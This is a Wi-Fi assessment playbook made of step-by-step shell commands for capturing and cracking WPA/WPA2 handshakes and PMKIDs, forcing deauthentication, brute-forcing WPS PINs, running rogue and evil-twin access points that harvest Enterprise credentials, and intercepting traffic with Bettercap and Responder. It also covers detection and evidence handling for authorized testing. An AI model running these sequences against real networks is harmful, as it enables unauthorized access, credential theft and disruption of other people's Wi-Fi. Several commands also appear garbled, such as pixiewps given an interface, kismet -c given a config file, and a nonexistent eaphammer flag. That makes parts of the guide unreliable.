# Wi-Fi Field Playbook

Operational procedures for Wi-Fi assessment: reconnaissance, capture, verifier extraction, offline auditing, rogue-AP/Enterprise testing, post-association validation, protocol research, and detection.

## Layer discipline

Tools occupy distinct layers. A capture tool obtains frames. A converter validates and extracts. An auditor tests candidates against a verifier. An orchestrator chains those steps. A menu message is not proof of a cryptographic break or of impact.

| Layer | Examples | Output that matters |
|---|---|---|
| Capture | airodump-ng, hcxdumptool, Kismet, tcpdump | Raw frames / PCAP / PCAPNG |
| Conversion | hcxpcapngtool, tshark, wifi_db | Verifier hashes, identities |
| Auditing | hashcat, john, reaver, bully, pixiewps, Wacker | Cracked key / PIN / candidate |
| Orchestration | airgeddon, wifite2, wifiphisher | Wrapped capture+audit, frontend only |
| Presentation | hostapd, wpa_supplicant, bettercap, EAPHammer | Client trust decision, traffic |

Preconditions that invalidate steps:

- Adapter must support monitor mode and injection. Known-good baseline: Atheros AR9271, ALFA AWUS036NHA. Confirm per adapter; internal laptop NICs commonly fail injection.
- 5 GHz capture/injection requires an adapter with 5 GHz radio **and** matching driver support; many USB dongles are 2.4 GHz only.
- 6 GHz support is tool-, adapter-, and workflow-dependent. Treat any 6 GHz claim as unverified until a second receiver confirms the frames.
- Research harnesses (mdk4, FragAttacks, WPAxFuzz, wifi-deauthentication, krackattacks-scripts, wifi-ftm) require their documented kernel/driver/positive-control device. A negative result outside that environment is meaningless.
- Prefer upstream releases. Distribution packages lag; CLIs change. Record exact versions of every tool used.
- Several high-ranking Airgeddon/Wifite2 results are old forks. Verify the upstream repository before trusting output.
- Integrated devices (WiFi Pineapple) have generation-specific radios/bands; community modules are unreviewed. Record device, firmware, and module version, and preserve the PCAP independently.

## Orchestrator frontends

### Airgeddon

**When to use:** You want one interactive console covering monitor setup, WPS, WPA/WPA2 capture and PMKID, offline audit, Enterprise, Evil Twin, and plugins.

Preconditions: Airgeddon v12.01 is menu-driven. Its "flags" are **environment variables** that configure the session (update suppression, tmux use), **not** selectors for attack, BSSID, or channel. There is no supported non-interactive attack selector. Use the menu for the workflow; use direct backend commands when automation must be reproducible.

1. Start the interactive UI. This command does not preselect an attack.

```bash
sudo bash ./airgeddon.sh
```

2. From the menu, choose the entry matching your target protocol (WEP / WPS / WPA / WPA2 / PMKID / Evil Twin / Enterprise).
3. Record the backend command the menu issues. Run that backend directly for reproducible automation and evidence.
4. Preserve the PCAP/PCAPNG and the exact Airgeddon version with the result.
5. For auxiliary orchestrator review:

```bash
# Review supported WEP/WPS/WPA capture workflows
sudo wifite --help

# Review rogue AP/captive/PBC options
sudo wifiphisher --help
```

### Wifite2

**When to use:** Automated WEP, WPS, and WPA/WPA2 capture with integrated cracking attempts, non-interactively.

Preconditions: Monitor-mode capable adapter. Do **not** trust frontend labels claiming offline cracking of a normal WPA3-SAE Commit/Confirm exchange; SAE requires a different path (see Wacker / SAE research harnesses).

1. Run with the target BSSID and channel constrained so the capture stays bounded.

```bash
sudo wifite -i wlan0 -b AA:BB:CC:DD:EE:FF -c 6
```

2. For interface selection and full option set:

```bash
sudo wifite --help
```

3. Capture the produced PCAP and the Wifite2 version string.
4. Extract and audit the verifier separately (hcxpcapngtool → hashcat) rather than trusting the frontend summary.

### Wifiphisher

**When to use:** Rogue-AP, captive-portal, and social-engineering scenarios, including PBC-state monitoring.

Preconditions: A second adapter for internet uplink is typical; confirm target client isolation behavior.

1. List available interfaces and options.

```bash
sudo wifiphisher --help
```

2. Start the rogue AP against a chosen BSSID.

```bash
sudo wifiphisher -a 0 -b AA:BB:CC:DD:EE:FF
```

3. Save the generated hostapd configuration and the packet trace so the client's trust decision, not a frontend status line, is the evidence.
4. Wifiphisher is not a WPA cryptographic cracker.

## Recon and passive capture

### Monitor mode setup and targeted capture (aircrack-ng)

**When to use:** You need frames for a specific BSSID/channel, or to confirm that a client is associating.

Preconditions: Root. Adapter confirmed to support monitor mode and injection.

1. Identify the wireless interface and its driver.

```bash
iwconfig
airmon-ng
```

2. Put the interface into monitor mode.

```bash
sudo airmon-ng start wlan0
```

3. Confirm the monitor-mode name (commonly `wlan0mon`).

```bash
sudo airmon-ng
```

4. Capture the target BSSID on a fixed channel.

```bash
sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w wpa_handshake wlan0mon
```

5. Force a re-handshake to obtain a full EAPOL exchange if the client is already associated.

```bash
sudo aireplay-ng -0 1 -a AA:BB:CC:DD:EE:FF wlan0mon
```

6. Verify the capture actually contains an EAPOL handshake and a non-zero message count before spending audit time on it.

```bash
tshark -r wpa_handshake-01.cap -Y "eapol" -T fields -e wlan.bssid -e eapol.type
```

### Passive discovery and distributed capture (Kismet)

**When to use:** You want broad, non-transmitting discovery across many BSSIDs, with GPS or a distributed sensor set.

Preconditions: Multiple sensors need synchronized time (NTP) and reachable capture/storage hosts.

1. List capture-capable interfaces.

```bash
kismet --list-interfaces
```

2. Run an in-console capture for the working interface.

```bash
kismet -c wlan0
```

3. For a headless sensor, write a config file that enables the interface and a named server, then start Kismet with it.

```bash
kismet -c /etc/kismet/kismet_site.conf
```

4. Confirm the server has the sensor listed and time offset is near zero on each sensor.
5. Kismet observes only; it produces no verifier and no impact.

### Frame dissection (Wireshark / tshark)

**When to use:** You need to prove what actually happened on the radio before concluding anything.

1. Filter to the target BSSID and the EAPOL frames.

```bash
tshark -r wpa_handshake-01.cap -Y "wlan.bssid==AA:BB:CC:DD:EE:FF && eapol" -V
```

2. Count EAPOL messages and key-data frames.

```bash
tshark -r wpa_handshake-01.cap -Y "eapol.key" -T fields -e wlan.da -e wlan.bssid
```

3. Extract the SSID/BSSID inventory from a capture.

```bash
tshark -r wpa_handshake-01.cap -T fields -e wlan.ssid -e wlan.bssid | sort -u
```

4. Save the filtered output as the evidence artifact.

### Correlated capture database (wifi_db)

**When to use:** You have many Aircrack-ng captures and need to correlate BSSID, ESSID, and station data across them.

1. Import the capture into the SQLite database.

```bash
python wifi_db.py --import capture -p /path/to/wpa_handshake-01.cap
```

2. List known access points and their statistics.

```bash
python wifi_db.py --show
```

### Active and passive 802.11 capture (hcxdumptool)

**When to use:** You need PMKID or SAE material for hcxtools-based auditing, especially on WPA3-SAE targets.

Preconditions: Adapter with monitor mode; driver permitting active probing. hcxdumptool targets specific interfaces and can transmit.

1. List interfaces.

```bash
sudo hcxdumptool --i wlan0
```

2. Capture PMKID and SAE material to PCAPNG.

```bash
sudo hcxdumptool -i wlan0 -w hcxdump.pcapng
```

3. Convert the capture into hcxtools hash input.

```bash
hcxpcapngtool -o hcx.hash -i hcxdump.pcapng
```

4. Confirm the hash count and types before auditing.

```bash
cat hcx.hash | wc -l
```

## Password and provisioning assessment

### Offline WPA/WPA2 auditing with Hashcat

**When to use:** You hold a valid EAPOL/PMKID verifier and need candidate testing.

Preconditions: Verifier format must match the mode. A WPA2 EAPOL verifier, a PMKID, and a SAE exchange are not interchangeable. Hashcat must support the hash mode ID in your build.

1. Extract the PMKID from a capture.

```bash
hcxpcapngtool -o pmkid.hash -i wpa_handshake-01.cap
```

2. Extract an EAPOL/handshake hash from a capture.

```bash
hcxpcapngtool -o eapol.hash -i wpa_handshake-01.cap
```

3. Identify the mode ID in the produced hash file.

```bash
cat eapol.hash
```

4. Run a candidate attack against the matching mode (22000 = PMKID, 2500 = WPA2-EAPOL).

```bash
hashcat -m 22000 pmkid.hash -w 3 --status
hashcat -m 2500 eapol.hash -w 3 --status
```

5. Use a curated candidate list if organizational context allows it.

```bash
hashcat -m 22000 pmkid.hash wordlist.txt -w 3 --status
```

6. Report the recovered key alongside the exact hash file and hashcat version.
7. Alternative formats: John the Ripper jumbo for PMKID/EAPOL variants.

```bash
john --format=PMKID pmkid.hash
```

### WPS PIN assessment

**When to use:** The target exposes WPS and you need the PIN, including Pixie Dust on susceptible chipsets.

Preconditions: WPS enabled and reachable. Rate-limiting and lockout behavior change results; work slowly. Pixiewps passive recovery supports only certain chipsets and only M1–M7 as documented.

1. Identify WPS state (locked, unlocked, already configured) before attacking.

```bash
sudo wifite --wps
```

2. Run Reaver against the target.

```bash
sudo reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -v
```

3. Run Bully for an alternate implementation or when Reaver stalls.

```bash
sudo bully wlan0mon -b AA:BB:CC:DD:EE:FF
```

4. Attempt Pixie Dust offline/weak-PRNG recovery where the chipset qualifies.

```bash
sudo pixiewps -i wlan0mon -b AA:BB:CC:DD:EE:FF
```

5. Record which tool produced the PIN, the WPS lockout status, and timestamps.

### WPA3-SAE candidate testing (Wacker)

**When to use:** The target is WPA3-SAE and you want to test candidate passphrases **online** against the live handshake.

Preconditions: Online testing — the target must run the SAE exchange with each candidate. No offline SAE verifier cracking.

1. Point Wacker at the interface and target.

```bash
sudo python3 wacker.py -i wlan0mon -b AA:BB:CC:DD:EE:FF
```

2. Supply candidates interactively as prompted by the tool.
3. Record SAE commit/confirm exchanges you captured as evidence of each attempt.
4. Combine with dragondrain-and-time / dragonslayer only in their documented environment for SAE protocol validation.

## Rogue AP, client and Enterprise testing

### Reference AP and supplicant (hostapd / wpa_supplicant)

**When to use:** You need a controlled AP with a known configuration, or to validate a supplicant/client's behavior deterministically.

Preconditions: Second adapter; regulatory domain set; hostapd build with the needed driver backend.

1. Write the AP configuration.

```bash
cat > hostapd.conf <<'EOF'
interface=wlan1
driver=nl80211
ssid=AssessmentAP
hw_mode=g
channel=6
wpa=2
wpa_passphrase=assessmentlab
rsn_pairwise=CCMP
wpa_key_mgmt=WPA-PSK
EOF
```

2. Start the AP and watch its association log.

```bash
sudo hostapd -t -d hostapd.conf
```

3. Validate a client with the matching supplicant configuration.

```bash
cat > wpa_supplicant.conf <<'EOF'
network={
    ssid="AssessmentAP"
    psk=assessmentlab
}
EOF
```

4. Save hostapd's log as the evidence of the client's association decision.
5. Extend to 802.1X/DPP only with the matching `wpa_key_mgmt` and RADIUS configuration.

### Rogue AP and captive portal (Wifiphisher, Pineapple)

**When to use:** Testing client trust in SSID association and captive-portal behavior.

Preconditions: Explicitly scoped engagement; Pineapple generation determines band support and available modules.

1. Start the rogue AP (see Wifiphisher section above).
2. On a Pineapple, enable the required module (PineAP/hostapd, capture, deauth) and confirm the radio band matches the target.
3. Capture the client's probe/authentication exchange.
4. Archive: device model, firmware version, module versions, hostapd config, packet trace.

### Enterprise Evil Twin and client attacks (EAPHammer)

**When to use:** You need to test how a client responds to a malicious 802.1X server or a malicious AP relaying credentials.

Preconditions: EAP-TLS/TTLS/GTP support depends on the build; a controlled AAA server (FreeRADIUS) and prepared credentials are needed for testing flows.

1. List available EAP methods and interfaces.

```bash
sudo ./eaphammer -i wlan1
```

2. Start the malicious AP against the target BSSID.

```bash
sudo ./eaphammer -i wlan1 -b AA:BB:CC:DD:EE:FF --evil-twins
```

3. Capture the EAP exchange and the client certificate/identity material transmitted.
4. Save the PCAP and the EAPHammer version.

### Enterprise credential capture and method probing

**When to use:** You need to validate whether clients accept a given EAP method, or test an enterprise credential presentation surface.

```bash
# hostapd-wpe: enterprise credential capture
sudo hostapd-wpe -i wlan1 -c wpa.conf

# EAP_buster: probe supported EAP methods
sudo ./eap_buster -i wlan1

# FreeRADIUS: controlled AAA server for validation
sudo radiusd -X

# eapol_test: controlled supplicant validation
sudo eapol_test -c wpa.conf -s 127.0.0.1 -p 1812 -a 127.0.0.1 -p 1813
```

- wpa_sycophant: PEAP-MSCHAPv2 relay client; use only with an authorized, isolated test network.
- Assless CHAPs: recovers candidate NT hashes from MSCHAPv2/NTLMv1 against a prepared database — preconditions are the prepared hash database and a captured challenge/response pair.
- EAP method support on clients varies; record which methods each client accepted.

## Post-association testing

**When to use:** A controlled client has joined and you need to validate local-network trust handling.

Preconditions: Scope every listener and spoofing module to the interface and address range. Wi-Fi association does not constrain these tools to one application or identity.

### Local-network MitM (Bettercap)

1. Enumerate interfaces and neighbors.

```bash
sudo bettercap -eval
```

2. Run the HTTP(S) proxy against the client.

```bash
sudo bettercap -eval "net.recon on; set net.proxysrv.port 8080; net.proxysrv on; http.proxy on"
```

3. Bettercap's ARP/DNS spoofing modules affect the whole segment — scope or isolate.
4. Save the proxied session transcript as evidence.

### Explicit proxy and test CA (mitmproxy)

**When to use:** Application-layer validation with a trusted test CA, avoiding network-wide spoofing.

1. Start the transparent/explicit proxy and install the test CA.

```bash
mitmproxy --mode regular --listen-port 8080 --set confdir=~/.mitmproxy
```

2. Point the client at the proxy and validate interception.
3. Archive the flow list and the CA fingerprint.

### Name-resolution and responder exposure (Responder / Inveigh)

**When to use:** Validating LLMNR/NBT-NS/mDNS/WPAD exposure with synthetic identities in a lab.

Preconditions: Isolated segment. Enable only the modules you intend to exercise — synthetic identities, not harvested credentials.

1. Run Responder in the lab interface only.

```bash
sudo python3 Responder.py -I wlan1 -v
```

2. Run Inveigh for the equivalent discovery set.

```bash
sudo Inveigh -i wlan1 -S -L
```

3. Record which name-resolution protocols answered.

## DoS and protocol research

Preconditions for **every** item below: reproduce the documented environment exactly (kernel, driver, or positive-control device), and confirm transmitted frames with a second receiver before interpreting a negative result.

### Management/control-frame stress (mdk4)

```bash
sudo mdk4 wlan0mon
```

Scope channel and client list; run only in the authorized test window.

### Fragmentation and aggregation validation (FragAttacks)

```bash
sudo ./FragAttacks.py wlan0mon
```

### SSID Confusion validation

```bash
sudo python3 ssid_confusion.py -i wlan0mon
```

### Client-isolation bypass (AirSnitch, MacStealer)

```bash
sudo ./air_snitch wlan0mon
sudo ./MacStealer wlan0mon
```

Both target client-isolation primitives; verify with a second receiver and a client that genuinely relies on isolation.

### Raw injection correctness (wifi-injection)

**When to use:** Before any injection-dependent test, prove the adapter and driver can inject correctly.

```bash
sudo python2 wifi-injection.py -i wlan0mon
```

### Dragonblood / SAE / EAP-pwd validation

```bash
sudo ./dragondrain-and-time.py -i wlan0mon
sudo ./dragonslayer.py -i wlan0mon
```

### 802.11 and SAE fuzzing (WPAxFuzz)

```bash
sudo ./WPAxFuzz -i wlan0mon
```

### Deauthentication and PMF state machine (wifi-deauthentication, PMFInspect)

```bash
sudo ./wifi-deauth.py wlan0mon
sudo ./PMFInspect -i wlan0mon
```

PMFInspect: inspect IoT PMF negotiation, then correlate bounded deauth/disassoc tests with device behavior.

### KRACK patch-status reproduction

```bash
sudo ./krackattacks-scripts/test.sh
```

### Wi-Fi FTM/ranging manipulation (wifi-ftm)

```bash
sudo ./wifi-ftm -i wlan0mon
```

Hardware-specific; document the exact chipset and firmware.

## Detection and monitoring

**When to use:** You need to know whether the technique above was visible to defenders, and validate your own detection coverage.

Preconditions: Passive WIDS data is only meaningful when correlated with controller, RADIUS, switch, and endpoint state.

| Tool | Focus |
|---|---|
| Kismet alerts | fingerprint, trend, stateful WIDS alerts |
| nzyme | monitoring, fingerprinting, alerting |
| Wireshark / tshark | packet-level validation and alert triage |

1. Start nzyme against the capture interface.

```bash
nzyme -i wlan0
```

2. Review Kismet alerts from the run.
3. Triage an alert at packet level.

```bash
tshark -r capture.pcapng -Y "wlan.fc.type_subtype==0x000b" -T fields -e wlan.sa -e wlan.da -e wlan.bssid
```

4. Correlate WIDS timestamps with controller/RADIUS/switch logs before concluding a detection gap.

## Evidence handling

**When to use:** Before writing any finding, so the result is reproducible by a third party.

1. Preserve the raw PCAP/PCAPNG unmodified.
2. Record: tool name, exact version, adapter model, driver, firmware, channel, BSSID, interface, and timestamps.
3. Record the exact backend command, not the orchestrator menu path.
4. Record the verifier hash file, its hash mode ID, and the audit output.
5. Record the hostapd/supplicant configuration and the client's association or EAP response.
6. Store artifacts per engagement, separate from tooling directories.
